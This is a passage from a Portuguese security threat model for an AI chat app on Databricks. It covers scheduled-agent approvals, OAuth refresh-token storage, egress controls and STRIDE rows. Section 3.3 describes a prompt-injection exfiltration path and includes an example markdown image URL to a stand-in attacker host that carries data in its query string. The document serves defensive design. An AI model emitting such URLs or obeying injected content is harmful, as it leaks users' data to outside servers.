| Uma execução sem supervisão | Nada é capturado sob o service principal do app: uma View precisa de uma pessoa para clicar |

Riscos residuais, registrados de propósito: a View é servida da própria origem deste app (nenhum host de referência elegível faz isso; a diretiva `sandbox` da CSP e o atributo do iframe são duas camadas independentes, e se viu em uma verificação real que o proxy do Apps não modifica esses cabeçalhos, veja a seção 7.1); o App de outro participante não é servido (view, contexto e chamadas de tool respondem 403 `payload_author_only`, a menos que a política do admin suspenda); uma foto guardada sobrevive a uma correção no servidor MCP (é o que foi mostrado na hora da chamada, o `sha256` vai para o log, e ela é apagada junto com o chat).

### 3.2 Execuções sem supervisão: um agente agendado age sem ninguém olhando

Quando o operador define `AGENTS_ENABLED=1` e um administrador liga os agentes agendados, um agente aprovado executa um turno de chat em um temporizador. Não há ninguém presente para notar uma ação errada, então os controles ficam antes da execução e na sua identidade. Runbook e medições: [`docs/operations.md` §6.14 e §6.15](operations.md#614-execuções-sem-supervisão-identidade); desenho: [ADR-0018](../adr/0018-unattended-agent-runs.md).

| Ameaça | Controle (e o que uma execução real mostrou) |
|---|---|
| Um agente faz mais do que o aprovador viu | Um administrador aprova a forma canônica da definição exata (hash); o gatilho do banco anula a aprovação em qualquer edição, e a execução reverifica o hash, o modelo, as ferramentas e a política da organização ao começar. A aprovação expira (90 dias por padrão) e um revoke limpa `next_run_at` e desativa o agente na hora (visto na resposta da API) |
| A execução toma emprestada a credencial de uma pessoa | A identidade da execução é o service principal do app para o modelo, as ferramentas e o MCP; a identidade do dono apenas para as linhas do próprio dono (segurança por linha). Serviços de classe `per_user`, `shared` e `unverified` são recusados ao salvar o agente (`mcp_class_refused`, `mcp_not_in_catalog`), uma referência de conexão pessoal é `tool_unknown`, e a própria execução falha fechada com `sp_no_user_credentials` |
| O service principal vê mais dados que o dono (ou menos) | Documentado, não removido: `genie_one` e serviços MCP de classe `databricks` usam as permissões do Unity Catalog do service principal. A tela de aprovação nomeia a identidade por ferramenta; dê ao service principal apenas dados que todo dono de agente pode ver |
| O mesmo slot roda duas vezes, em duas réplicas | Uma assunção por ocorrência sob chave única e uma lease por execução; em três slots de hora em hora em dois apps (um slot com o outro app parado) houve 3 execuções e 3 slots distintos |
| Uma execução se perde quando o app para | A lease expira (120 s) e uma réplica sobrevivente registra `failed/lease_expired` ao acordar, até 15 minutos depois; a execução não é repetida. A chamada ao modelo em andamento de uma execução interrompida é cobrada, mas não grava linha no ledger |
| Custo descontrolado | Um teto por execução (1,00 USD por padrão) e um timeout; toda chamada leva `usage_context` `ai_prism_run_kind = scheduled` com os ids do agente e da execução (nunca um e-mail), então o gasto é atribuível em `system.serving.endpoint_usage` |
| Uma execução sem supervisão mostra uma View ou envia uma mensagem | Nada é capturado sob o service principal (MCP Apps), e a execução não tem compositor |

Riscos residuais, registrados de propósito: um administrador pode aprovar o próprio agente (auditado); o caso do app parado acima deixou uma linha `running` por cerca de 15 minutos; se um endpoint de serving restrito exige permissão explícita para o service principal, e o caminho `sp_no_user_credentials` em tempo de execução, não foram exercitados ao vivo (as recusas ao salvar foram). Uma tentativa de forjar uma linha aprovada que nomeia um serviço pessoal com um `UPDATE` (como a identidade admin sem usuário) foi desfeita pela proteção do banco: a linha voltou a `draft` com a aprovação limpa, e executar agora respondeu `409 not_approved`. Inserir uma linha já aprovada como a identidade de seed não foi tentado.

### 3.2.1 Tarefas agendadas que rodam como o usuário: a aresta da bridge

*Substituída pela [3.2.2](#322-agendamentos-offline-a-aresta-da-autorização-offline); esta é a aresta do desenho anterior, mantida enquanto `SCHEDULES_IDENTITY=bridge` ainda puder selecioná-lo.* As [tarefas agendadas](schedules.md) executam um turno **como a pessoa**, por meio de um job de bridge por usuário (`SCHEDULES_ENABLED=1`). Fronteiras de confiança: (1) navegador para o app, inalterada; (2) o service principal do app para o job de bridge do usuário, somente `CAN_MANAGE_RUN`; (3) bridge para o app, um token emitido pela plataforma com o app como audience, os escopos do app, 1 h, `sub` = o usuário; (4) dentro do job, todos os direitos do usuário, e **só o arquivo do próprio usuário roda ali**.

**A nova aresta, dita sem rodeios.** Um service principal do app comprometido pode iniciar a bridge de um usuário em um horário que ele escolher. Isso dá ao app um token do usuário **enquanto a pessoa está ausente**. Hoje o app só recebe um enquanto a pessoa está ativa. O **escopo** não é maior (os `user_api_scopes` do app, iguais aos de um turno interativo); a **janela** é maior.

| Ameaça | Controle |
|---|---|
| O app aciona bridges à vontade | O freio próprio da bridge de 1.200 fires por 24 h (24 × o teto de 50 agendamentos), contado a partir do histórico de execuções do job por um código que o service principal não pode alterar; o `fire` aceita apenas um despacho `dispatched` do próprio chamador, com no máximo 30 minutos, uma única vez; o usuário revoga apagando o job ou removendo a concessão; o administrador, desligando o envelope ou desabilitando o app. O texto de ativação divulga a aresta |
| O app reescreve o código da bridge e depois a aciona (todos os direitos do usuário) | O `bridge.py` fica na pasta pessoal do usuário, onde o service principal não grava; o notebook de ativação fica na pasta do bundle implantado, onde o service principal **não** tem nenhuma permissão e que nunca é `/Workspace/Shared`; o job de configuração do deploy verifica isso e faz o deploy falhar caso contrário. A verificação de registro recusa qualquer nível do service principal acima de `CAN_MANAGE_RUN` (`sp_permission_too_broad`) |
| A lista de acesso da bridge é ampliada depois do registro | **Risco residual, registrado.** `CAN_MANAGE_RUN` não consegue ler a lista de permissões (403), então o registro depende do autorrelato do dono. Só o dono ou um administrador do workspace pode ampliá-la. Limitado por: uma nova verificação das configurações a cada 24 h no máximo (caminho da tarefa, `run_as`, cron, trigger e tags geram `bridge_unverified`) e pelo `bridge.py` lendo a própria ACL a cada fire e se recusando a disparar. Nunca amplie essa ACL |
| A troca de token | O script fixa no código a única troca que funciona (subject type de personal access token, requested type de access token), solicita os escopos efetivos atuais do app, nunca `all-apis`, e nunca imprime um token |
| Segredos e PII | Nenhum segredo novo, nada no Lakebase, nada nos parâmetros do job além do id de despacho. Os nomes dos jobs carregam o e-mail do dono (como o `run_as` na cobrança), já visível aos administradores do workspace. Nenhum prompt nem resposta entra no job |
| Ferramentas em um turno agendado | As ferramentas habilitadas do dono, admitidas de novo a cada execução (`admission.ts`); a identidade é o usuário, e a rota do turno agendado nunca alcança o caminho do service principal (um teste de lint garante) |

**Alternativas rejeitadas.**

- **N3, o escopo sandbox (zero cliques).** Permitiria ao app executar código arbitrário como o usuário sempre que ele estivesse ativo, com uma credencial de escopo não documentado: `all-apis` por outra porta. Beta e desligado por padrão. Rejeitada.
- **N4, `workspace.workspace` para o app gravar o código de ativação na pasta pessoal do usuário.** Não economiza nenhum clique (o usuário ainda executa a página uma vez), e o app poderia então **reescrever o `bridge.py`** e acioná-lo com todos os direitos do usuário. Rejeitada, com uma regra permanente: **nunca adicionar `workspace.workspace`, `jobs`, `sandbox` ou `all-apis` (nem um escopo de escrita de arquivos em uma pasta pessoal) aos `user_api_scopes`.** Um teste sobre o `databricks.yml` quebra o build se algum aparecer.

---

### 3.2.2 Agendamentos offline: a aresta da autorização offline

As [tarefas agendadas](schedules.md) executam um turno **como a pessoa** enquanto ela está offline, com um refresh token por usuário de uma integração de app OAuth **pública** (PKCE S256, sem client secret, refresh tokens de uso único, refresh deslizante de 90 dias dentro de uma autorização de 365 dias). Não existe job, notebook nem runtime. O único segredo é o chaveiro de chaves de token, no **key store configurado** (segredos do Unity Catalog por padrão; em um metastore no modelo de privilégios 1.0, um secret scope do workspace que o próprio app cria), que o service principal do app cria e rotaciona a cada 90 dias. Fronteiras de confiança: (1) navegador para o app, inalterada; (2) navegador para a página de autorização da plataforma, uma vez, em uma janela que se fecha sozinha; (3) app para o endpoint de token, só com o refresh token; (4) app para o key store com a própria credencial de plataforma.

**O que mudou em relação à bridge, dito sem rodeios.** O AI Prism agora **guarda um refresh token criptografado** de cada usuário que confirmou um agendamento. A bridge não guardava nada e podia ser desligada apagando um job. Em troca, não há código executando com todos os direitos do usuário, os escopos são mais estreitos que os do app e a jornada funciona sem ninguém presente.

| Propriedade | Bridge (3.2.1) | Autorização offline (esta seção) |
|---|---|---|
| Credencial permanente em poder do AI Prism | nenhuma | um refresh token criptografado por usuário com agendamento e um chaveiro no key store. Não existe client secret |
| Um dump do banco sozinho | nada | só texto cifrado; a chave não está no banco |
| Um dump mais a chave | n/a | os refresh tokens passam a ser utilizáveis. Limitado pela lista de escopos (sem execução de código), pela rotação de uso único (um token gasto é tolerado de novo por cerca de um segundo e recusado após cerca de dois minutos, quando também revoga o token mais novo: quem apresentar um token gasto tarde encerra a autorização para os dois lados, percebido na próxima execução ou no keep-alive, e o usuário renova com um clique) e pela recusa a usuário desativado |
| Um refresh token em texto puro vaza (um bug de log, um heap dump) | n/a | utilizável até ser usado uma vez ou expirar. É o custo real de um cliente público. Mitigações: testes que garantem que nenhum token chega a log, resposta ou linha de auditoria; rotação de uso único (RFC 9700 §2.2.2); renovação a cada hora enquanto existir um agendamento |
| App totalmente comprometido, atacante dentro | o service principal inicia bridges à vontade (freio de 1.200 por dia) | o atacante emite tokens dos escopos offline para todo titular de autorização. Capacidade equivalente, escopos mais estreitos |
| Depois que o atacante é expulso | nada persiste além dos tokens de uma hora já emitidos | refresh tokens roubados continuam funcionando até serem apagados na plataforma, porque revogar um consentimento não mata tokens. **Apague a integração (o refresh passa a ser recusado com `401 invalid_client`; a rapidez com que as autorizações ativas param não foi medida), rotacione a chave e recrie a integração**: veja o [runbook](schedules.md#runbook-de-incidente) |
| Execução de código como o usuário | nenhuma para o service principal, mas o `bridge.py` do usuário rodava com todos os direitos dele | nenhuma: sem job, sem runtime e sem escopo que escreva conteúdo executável |
| Teto de escopo de um turno sem supervisão | o `user_api_scopes` do app | `OFFLINE_SCOPES`, um subconjunto deles, sem escopos de arquivos, MCP externo e catálogo, mais apenas os escopos de login `openid`, `email` e `offline_access`; `FORBIDDEN_SCOPES` recusados no callback, por um teste de lint e pelo script de deploy |
| Vínculo de identidade | a plataforma emitia por execução | o callback exige que o usuário conectado (`x-forwarded-email`) seja igual ao dono do state e à própria informação da plataforma sobre quem autorizou (`SCIM Me`); cada emissão verifica `active` de novo |
| Revogação pelo usuário | apagar o job | **Desativar** apaga a linha; o token da plataforma morre em até uma hora |
| Interruptor do administrador | envelope desligado | envelope desligado (imediato: nenhum token de usuário é apresentado, nem pelo keep-alive) ou apagar a integração (todos os usuários; o refresh é recusado com `401 invalid_client`) |
| Desligamento de pessoas | a chamada run-now era recusada | o refresh é recusado e `Me.active` é verificado a cada emissão; `CAN_USE` no app também é verificado |
| Quem pode ler a chave | n/a | com `uc`: só o service principal do app (o dono); metastore admins e quem tem `MANAGE` não leem um valor, mas podem conceder a si mesmos `READ SECRET`, o que é auditado. Com `secret_scope` (só metastores antigos): o service principal do app **e todo administrador do workspace**, sem nenhum grant, mais quem um titular de `MANAGE` adicionar; as leituras são auditadas (`service_name = 'secrets'`), não impedidas, e o app se recusa a criar uma chave a menos que a ACL do scope seja exatamente `{service principal do app: MANAGE}` (`key_store_exposed`) |
| Auditoria | o histórico de execuções do job | a emissão de token sob a integração no log de auditoria da conta e `getSecret` por entidade em `system.access.audit` (consulta em [schedules.md](schedules.md#auditoria)) |

**Riscos residuais, aceitos e registrados.**

- Sem client secret: um refresh token em texto puro que vaze funciona sozinho até ser usado ou expirar.
- A autorização dura 365 dias (a plataforma exige um limite absoluto com tokens de uso único); dentro dela o refresh desliza enquanto o dono estiver ativo, tiver um agendamento e mantiver `CAN_USE`, e cada emissão confere os dois de novo. Os últimos 30 dias mostram um **Renovar** de um clique.
- Metastore admins podem conceder a si mesmos acesso de leitura à chave; a consulta de auditoria é o controle.
- Em um metastore no modelo de privilégios 1.0 a chave vive em um secret scope criado pelo app, que todo administrador do workspace pode ler sem um grant. Isso é aceito só para metastores antigos (o deploy escolhe `uc` onde funcionar e nunca move um `uc` registrado para um scope por conta própria), tem o backend e o local exibidos no card do admin (o card não diz que os administradores podem lê-lo) e é coberto pela consulta de auditoria do scope em [schedules.md](schedules.md#auditoria). Com o interruptor desligado, nenhum novo uso de credencial de usuário começa; uma chamada que já passou do portão ainda pode sair: no máximo uma por fluxo por usuário por réplica, ou seja, no máximo duas.
- Suposições que a plataforma não documenta e que não foram sondadas ao vivo: que uma integração pública devolve um refresh token e o rotaciona, as strings exatas de escopo, o formato das requisições dos segredos do Unity Catalog, a redação do `invalid_client` depois da exclusão e a chave `request_params` da auditoria. Elas ficam em um só lugar no código (`shared/schedulesOauth.ts`, `server/ucSecrets.ts`) e estão listadas nos pull requests em "Checked by T0".

**Alternativas rejeitadas.** Um cliente confidencial com client secret (não há chamada de rotação, então o vencimento exigiria um account admin e que todo usuário autorizasse de novo); uma chave em um secret scope ligado ao app como recurso (texto puro na página Environment do app; o scope criado pelo app em metastores antigos não é um recurso do app e não aparece ali); uma chave estática para sempre; a bridge por escopos de jobs, sandbox ou workspace (execução de código como o usuário); `run_as` de administrador (nunca); renovar só quando o usuário voltar a visitar (não roda offline). Regra permanente: **nunca adicionar `all-apis`, `jobs`, `workspace`, `sandbox`, `files`, `apps`, `clusters`, `pipelines` ou `postgres` aos escopos offline.**

### 3.3 Saída do modelo: o texto do modelo é um canal de saída

O texto que o modelo escreve pode ser induzido por qualquer coisa que ele leia (um documento, uma página web, um resultado de MCP ou do Genie). Uma URL nesse texto pode carregar dados (`![x](https://atacante.example/p.png?d=<dados>)`): o navegador a busca sem nenhum clique, e o servidor do atacante recebe a query string. O mesmo vale para uma fonte, folha de estilo ou script remoto em um documento, slide ou cartão de design system, e para argumentos de ferramentas. Antes da 2.0.0 isso estava aberto (a resposta para "estamos expostos?" é: atualize).

| Canal | Controle na 2.0.0 | Resíduo |
|---|---|---|
| Imagem, fonte, folha de estilo, mídia, conexão ou frame no shell, documentos, slides, frame de exportação e janela de impressão (streaming, histórico, mensagens antigas) | CSP aplicada, um cabeçalho herdado pelos frames `srcdoc`; a lista do admin abre só fontes de imagem, fonte e estilo (C23) | `CSP_EGRESS=report` a remove de propósito; uma origem permitida recebe o que estiver nas suas URLs |
| Imagem externa em uma resposta ou documento | Marcador com o host, sem "carregar mesmo assim" | Um link que o usuário escolhe abrir é uma ação do usuário, não um caminho sem clique |
| HTML de slide (manipuladores, `<base>`, `<meta http-equiv>`, `<link>`, `url()` e `@import` remotos) | Sanitizador de decks ao salvar e ao ler, cópias incluídas | Um desvio do sanitizador é pego pela CSP |
| Script remoto de um cartão de design system ou de um slide | `script-src 'self' 'unsafe-inline'`: scripts remotos bloqueados, nunca uma origem da lista | Script inline em um frame isolado ainda pode usar WebRTC; a navegação do frame é bloqueada por `frame-src`. Exige frames em origem própria (2.x) |
| `web_fetch` com uma URL inventada pelo modelo | Procedência: só texto digitado e resultados de `web_search`/`web_fetch` | Uma URL que o usuário digitou ou que uma busca listou é confiável por desenho |
| Imagem ou exportação armazenada aberta como página | CSP de sandbox e `nosniff` nas rotas de bytes; `attachment` para downloads, exportações e imagens armazenadas que não são raster (SVG); uma imagem raster continua inline para `<img>` | Nenhum conhecido |
| Argumentos de ferramentas (MCP externo que escreve ou publica, ferramenta Python com rede, consulta de busca web) | Não é um caminho do navegador; orientação ao admin no [§6.17 de operações](operations.md#617-csp-de-saída-200-permitir-uma-origem-interruptor-de-emergência-ler-os-logs): política de rede serverless restritiva, desativar ferramentas MCP de escrita/publicação desnecessárias, a busca web vai ao provedor que o admin escolheu | Confirmação antes de ferramentas MCP externas que não são somente leitura está prevista para a 2.1 |

Detecção: `egress_blocked` (servidor) e `csp_violation` (navegador). Valores que carregam URL nunca mantêm caminho nem query: `egress_blocked.hosts` guarda nomes de host, `csp_violation.blocked` guarda uma origem (esquema, host, porta não padrão) ou uma palavra-chave da CSP (cortado em 120 caracteres: uma origem muito longa pode ser truncada, sem marcador). Os demais campos são operacionais: `surface`, `kind`, `count`, `route`, `truncated` (só quando verdadeiro) e `directive`, `disposition`, `document` (só para `about:srcdoc` ou `about:blank`), mais `request_id`, `user_hash` e `route` do logger.

## 4. Identidade e autorização por recurso

O app não tem login próprio. Cada requisição chega com a identidade do proxy e o
token OAuth do usuário. A tabela mostra qual identidade é usada em cada recurso
(verificado no código):

| Recurso | Identidade usada | Código | Efeito de segurança |
|---|---|---|---|
| Model Serving / AI Gateway (chat, embeddings, transcrição) | **OBO** (`serving.serving-endpoints`) | `server/llm.ts`, `server/serving.ts` | O gateway atribui o custo e aplica permissões do usuário. |
| Genie (espaços e Genie One MCP) | **OBO** (`dashboards.genie`, `genie`) | `server/genie.ts` | O usuário só consulta espaços que pode acessar. |
| SQL Warehouse (UC Functions, Python UDF, DDL do Volume) | **OBO** (`sql`) — `execStatement(userToken, …)` | `server/warehouse.ts`, `server/domains/chat/tools.ts` | Execução limitada ao que o usuário pode executar. |
| Vector Search | **OBO** | `server/domains/chat/vectorSearch.ts` | Idem. |
| MCP externo do usuário (conexões próprias) | **Token do usuário** por conexão | `server/domains/mcp/externalMcp.ts`, `server/domains/mcp/mcpClient.ts` | Cada conexão só é usada pelo usuário que a criou. |
| Catálogo de MCP (sugestões do workspace) | **SP** (`all-apis`), só para listar | `listMcpServicesViaSp` em `server/domains/mcp/externalMcp.ts` | Só sugestões; a validação continua OBO. |
| Lakebase (chats, artefatos, ledger, admins) | **SP** por padrão; **papel do próprio chamador** como fallback (sem credenciais do SP, o caminho por usuário é usado diretamente, sem nova tentativa, até a configuração mudar; só quando um SP configurado não consegue fazer login nem alcançar o banco ele é rebaixado, com nova tentativa após 5 minutos) | `server/db/pool.ts` (`createWithClient`, `userPath`, `withTx`, `getSpPool`) | O SP tem DML nas tabelas do schema `ai_prism` (`migrate.mjs grants`), **filtrado por RLS com `FORCE`** (0003, 0005): as linhas da própria transação, mais os chats de projeto dos projetos de que ela é membro; as tabelas de admin são lidas por todos e escritas só com `app.is_admin = 'on'`; `admin_audit` só é lida com a flag; `usage_ledger` também pode ser lido por inteiro por uma transação com a flag de admin que traga uma identidade (`aipa_admin_read`, migração 0010, ADR 0015, só SELECT); a participação em projetos é `aip_my_project_ids()` a partir da migração 0008 (ADR 0016). Um papel de fallback superusuário ou com `BYPASSRLS` é recusado com 503 antes de qualquer consulta (G15). Ver G2. |
| Volume de imagens | **SP** quando disponível, senão o token do usuário | `server/imageStore.ts` (`storageToken`) | Leitura só após consulta de dono no banco. |
| Grupos de admin (SCIM `Me`) | **Token do usuário** | `server/authz.ts` (`userGroups`) | Falha de SCIM degrada para "sem grupos", sem liberar acesso. |
| Grupos de membros de projeto (SCIM `Me`) | **Token do usuário** | `server/access.ts` (`createGroupResolver`), por transação via `withTx` | Falha fechada: erro, timeout ou corpo inesperado = nenhum grupo (TB9). |

**Autorização no app.** Três níveis: `requireAdmin` nas rotas `/api/admin/*` e nas
de templates globais (`server/index.js`); `isOwner` por `APP_OWNER_EMAIL`; `isAdmin`
por `app_admins` (e-mail ou grupo). Dono de sessão, mensagem, artefato e imagem é
verificado no banco com `user_email` (ex.: `fetchActiveMessages` faz JOIN com
`chat_sessions` pelo dono; `POST /api/chat` responde 403 para uma sessão a que o chamador não tem acesso: nem dono nem membro do seu projeto; `sessionAccessSql`, `server/ownerScopedWrites.ts`).

---

## 5. Controles presentes

| ID | Controle | Implementação |
|---|---|---|
| C1 | Rejeição sem credencial de usuário | `auth()` responde 401 quando não há token (`server/index.js`). |
| C2 | Escopo de dados por dono | `WHERE user_email` e JOIN com `chat_sessions` em listas, leituras, buscas (`listSessions`, `fetchActiveMessages`, `retrieveRelevantMessages`, `searchSessionsByVector`). |
| C3 | Ownership verificado antes do stream | `POST /api/chat` checa `getSession` antes de abrir SSE (403 limpo). |
| C4 | Gate de admin | `requireAdmin` (`server/index.js`) para rotas de administração. |
| C5 | Anti-SSRF no fetch da web | `server/domains/web/web.ts`: bloqueia `localhost`, IPs privados (IPv4 e IPv6, inclusive mapeados), resolve o DNS antes de conectar e limita redirects. Coberto por teste em `server/domains/web/web.test.ts`. Endurecimento (`server/domains/web/webHardening.test.js`): a lista de endereços (`blockedAddressReason`, `server/a2aGuard.ts`) também decodifica o IPv4 embutido em 6to4 `2002::/16` e SIIT `::ffff:0:0/96` e recusa Teredo `2001::/32` e NAT64 de uso local `64:ff9b:1::/48`; o lookup fixado responde no tick seguinte, então uma falha síncrona de `connect()` (EHOSTUNREACH) rejeita o fetch em vez de derrubar o processo; o nome da conexão MCP vira um único segmento codificado em `externalMcpUrl` e `/api/mcp/connections/:name` responde 400 a nomes com caracteres de caminho ou query. |
| C6 | Markdown sem HTML cru | O cliente não usa `rehype-raw` (`client/src`): HTML embutido no markdown não é renderizado como HTML. |
| C7 | Slides isolados | `HtmlSlideFrame` usa `sandbox="allow-scripts"` (sem `allow-same-origin`: origem opaca, sem acesso a cookies/armazenamento do app). Outro iframe de preview usa `allow-same-origin` **sem** `allow-scripts`. |
| C8 | HTML de deck sanitizado | `sanitizeHtmlDeck` (`server/domains/chat/blocks.ts`) roda o sanitizador por lista de permissões (`server/sanitizeDsHtml.ts`) a cada gravação e a cada leitura, e `deckHtmlPolicy.js` confere o resultado. Defesa em profundidade: o sandbox e a CSP também valem. |
| C9 | Web search sob controle do admin | Só é registrado quando `WEB_SEARCH_CONNECTION` está configurada (`server/domains/chat/tools.ts`, `server/domains/chat/blocks.ts`). |
| C10 | Ferramentas com o próprio OBO | Execução de UC Functions e da UDF Python com o token do usuário (`server/warehouse.ts`, `server/domains/chat/tools.ts`). O processo do app não executa código gerado pelo modelo. |
| C11 | Limites de entrada | Limite de corpo JSON por classe de rota, numa tabela explícita (`JSON_ROUTE_LIMITS` em `server/middleware/security.ts`); toda rota de escrita tem classe, e um teste falha quando uma rota nova não escolhe a sua (`server/routes/routeTable.test.ts`). Classes: **1 MB** por padrão (`BODY_LIMIT_JSON`); 40 MB na importação/atualização de design system (`POST /api/deck-templates`, `PATCH /api/deck-templates/:id`, `label-assets`; `BODY_LIMIT_DECK_TEMPLATES`); 46 MiB nas escritas do estúdio com mídia, que levam slides, notas do apresentador e anexos como `data:` (`PATCH /api/decks/:id`, `POST /api/decks/:id/tweak`, `POST /api/decks/:id/export-html`, `POST /api/spreadsheets/:id/tweak`; `BODY_LIMIT_STUDIO_MEDIA`; medido: export de 40 slides com fundo de marca em cada um = 25,6 MB; derivado dos tetos de entrada do estúdio de deck: edição por IA com 4 anexos de 6 MiB + uma nota de 9 MiB + 40 slides cheios = 45,4 MB, mais ~6% de folga); 4 MB no salvamento de planilha (`PATCH /api/spreadsheets/:id`; `BODY_LIMIT_WORKBOOK`; 0,94 MB nos tetos do sanitizador). Upload do chat até 80 MB e 10 arquivos; upload de skill até 5 MB e 1 arquivo; arquivos de projeto até 25 MB e 10 por requisição, 50 por projeto, lidos só depois de conferir que o chamador é manage+ (`PROJECT_FILE_LIMITS`, `server/middleware/index.ts`; `POST /api/projects/:id/files`, excesso de tamanho ou de quantidade = 413). As rotas de escrita de projeto (`/api/projects…`) estão na classe padrão (1 MB). Acima do limite: 413 JSON. **Boot legado:** o limite é aplicado durante a leitura, então o corpo acima dele nunca é lido inteiro. **Boot legado:** o `body-parser` conta o próprio stream, com ou sem `Content-Length` (inclusive `Transfer-Encoding: chunked`). **Boot AppKit:** o `express.json` do próprio AppKit lê e parseia o corpo antes de toda a cadeia do app, em **toda** rota, até **64 MB** (`APPKIT_BODY_LIMIT` em `server/middleware/security.ts`, usado por `server/appkit.js`; um teste garante que nenhuma classe passa disso). Esse é o teto de memória por requisição sob o AppKit; o limite por rota continua valendo pelo `Content-Length` declarado (acima dele: 413), e um corpo JSON **sem** `Content-Length` recebe **411 Length Required**: o objeto parseado não mede o que veio pela rede (espaços e escapes somem no parse), então as rotas JSON exigem tamanho declarado sob o AppKit. A aplicação continua sendo a regra do `Content-Length` (413) e do chunked (411): é uma checagem de política, não uma proteção de memória, porque até 64 MB já foram lidos. Os anexos de imagem da edição por IA vão uma vez só por imagem raster (`client/src/lib/promptImages.js`), com um orçamento total de anexos (34M caracteres). O salvamento e a edição por IA do deck recusam, antes de ler o deck ou chamar um modelo, uma nota do apresentador acima de 9 MiB (bytes UTF-8, por slide), mais de 4 anexos ou um anexo acima de 6 MiB decodificado (um SVG conta a sua cópia raster): `413` com `code` e `limit`, que o estúdio mostra no idioma do usuário; o editor confere os mesmos tetos antes de enviar (`server/routes/decks.js`, `client/src/components/deck/deckInputBudgets.ts`). |
| C17 | Rate limit por usuário | Token bucket por identidade encaminhada pelo proxy (`x-forwarded-email`; IP só sem identidade): 120 requisições `/api`/min e 12 turnos/min (chat, continue, regenerate, compact e os tweaks dos estúdios), `RATE_LIMIT_API_PER_MIN` / `RATE_LIMIT_TURNS_PER_MIN` (`0` desliga). Excesso: 429 JSON com `Retry-After` (`server/middleware/rateLimit.ts`). Em memória, por processo. |
| C18 | CSP report-only com coleta | `Content-Security-Policy-Report-Only` com a política alvo (`default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; connect-src 'self'; frame-src 'self' blob:; frame-ancestors 'none'`) e `Permissions-Policy: microphone=(self), camera=()` em toda resposta; violações vão para `POST /api/csp-report`, que grava uma linha JSON por violação só com diretiva, origem bloqueada, caminho do documento e disposição (sem query, amostra ou e-mail), com teto por usuário (`CSP_REPORT_PER_MIN`, padrão 60) (`server/middleware/security.ts`). |
| C19 | Compartilhamento por projeto | Papéis owner > manage > view (`server/access.ts`), não-membro (admin do app incluído) recebe 404, membro sem papel 403; checagem e escrita na mesma transação (`server/db/projects.ts`); RLS `aipj_*` repete as regras no banco (migração 0005, TB9). |
| C12 | Segredos fora do repositório | `.gitignore` ignora `.env`; `.env.example` sem valores reais; SP credentials injetadas pelo runtime. |
| C13 | Dependências no artefato de deploy | O deploy roda o bundle esbuild em `server-dist/` (dependências de runtime embutidas) e `client/dist`. Só os PRs de release os commitam (decisão D5; a checagem de release na CI os mantém atualizados); PRs de feature, não. O `.npmrc` tem `omit=dev`, então o build do Apps instala só dependências de produção. |
| C14 | CI com lockfile | `npm ci --include=dev --ignore-scripts` em `.github/workflows/ci.yml`; permissões do `GITHUB_TOKEN` restritas a leitura. Uma etapa `npm audit` só de relatório também roda ali (a etapa `npm audit (report-only)`, `continue-on-error`): mostra os achados no log do job e não bloqueia nada (G9). |
| C15 | Escopos OBO mínimos declarados | `user_api_scopes` no `databricks.yml`, com motivo por escopo. Alguns escopos `catalog.*` estão marcados como vestigiais no próprio arquivo. |
| C16 | Limites de recursos | SQL Warehouse 2X-Small com `max_num_clusters: 1` e auto-stop de 10 min; Lakebase autoscaling 0,5–16 CU com suspensão após `lakebase_suspend_timeout` (padrão 600 s) (`databricks.yml`). |
| C20 | Logs estruturados e com redação | Toda linha de log do servidor é um objeto JSON com oito chaves fixas (`ts`, `level`, `request_id`, `user_hash`, `route`, `status`, `duration_ms`, `msg`); qualquer outro campo é descartado, e `msg` passa por `redact()` (e-mails, tokens bearer/PAT/JWT, parâmetros de query com token e instruções SQL) (`server/log.ts`, PR #78). Um teste falha se `console.*` aparecer em `server/` fora dos testes (`server/log.test.ts`, "no console.* left in server/"). |
| C21 | Verificação opcional do certificado do servidor Postgres | `pgSslOptions` (`server/db/pool.ts`): o TLS está ligado por padrão (`PGSSLMODE=require`, definido no `app.yaml`; `PGSSLMODE=disable` o desliga e serve só para um banco local); `PG_SSL_CA` ancora uma CA e liga a verificação; `PG_SSL_VERIFY=1` verifica contra o repositório de confiança do Node; um `0` explícito prevalece. **Desligada por padrão** até a cadeia do Lakebase ser confirmada contra o repositório de confiança do runtime (G-live-6). Testes: `server/pgSsl.test.ts`. PR #77. |
| C22 | Hash de auditoria com chave de um segredo do app | `auditHash` (`server/audit.ts`): com `APP_AUDIT_HASH_KEY` definida, o ator em `admin_audit` é `h2:` + HMAC-SHA256 do e-mail, não reversível por dicionário sem o segredo; veja a [§6.1](#61-correlacionando-a-trilha-de-auditoria-com-os-logs). PR #97. |
| C23 | Saída do modelo fechada em camadas (2.0.0) | CSP aplicada com `default-src`, `script-src 'self' 'unsafe-inline'`, `img-src`, `font-src`, `style-src`, `media-src`, `connect-src` e `frame-src` (`server/securityHeaders.ts`); lista de origens do admin (`app_settings.external_asset_origins`) e `EXTERNAL_ASSET_ORIGINS`, que abrem só fontes de imagem, fonte e estilo; marcador de imagem externa no chat e nos documentos; sanitizador de decks ao salvar e ao ler, inclusive cópias (`server/sanitizeDsHtml.ts`, `server/domains/chat/blocks.ts`); procedência de URL no `web_fetch`, só texto digitado e resultados web (`server/domains/web/web.ts`); logs `egress_blocked` e `csp_violation` (`server/egressLog.ts`, `server/middleware/security.ts`); CSP de sandbox e `nosniff` nas rotas de bytes de artefatos, com `attachment` para downloads, exportações e imagens armazenadas que não são raster (`server/artifactHeaders.ts`). `CSP_EGRESS=report` desliga só a parte do navegador. |

---

## 6. STRIDE

Cada linha é uma ameaça concreta ao código atual. "Risco residual" é o que continua
aberto depois dos controles de [§5](#5-controles-presentes).

| Categoria | Ameaça concreta | Controles | Risco residual / lacuna | Ação recomendada |
|---|---|---|---|---|
| **S**poofing | Chamada direta ao app com `x-forwarded-access-token` sem `x-forwarded-email` (G1). | C1, `server/requestIdentity.ts` | Baixo (G1 fechada): no runtime de Apps não há fallback de ambiente e a resposta é 401; a identidade de ambiente só existe com `LOCAL_DEV_MODE=1` ou `LOCAL_DEV_IDENTITY=1` e sem `DATABRICKS_APP_*`. | Nunca definir `LOCAL_DEV_MODE` em ambiente implantado. |
| **S**poofing | Requisição que chega ao processo sem o proxy (ou com header repassado) com `x-forwarded-email` de outra pessoa e qualquer token. | Vínculo e-mail ↔ token (`server/identityBinding.ts`) | Baixo: 401 com divergência ou token inválido; resta o caso do workspace fora do ar (aceita com aviso) e o de token válido roubado. | Manter `IDENTITY_BINDING=enforce`; confirmar com a plataforma que o container só é alcançável pelo proxy. |
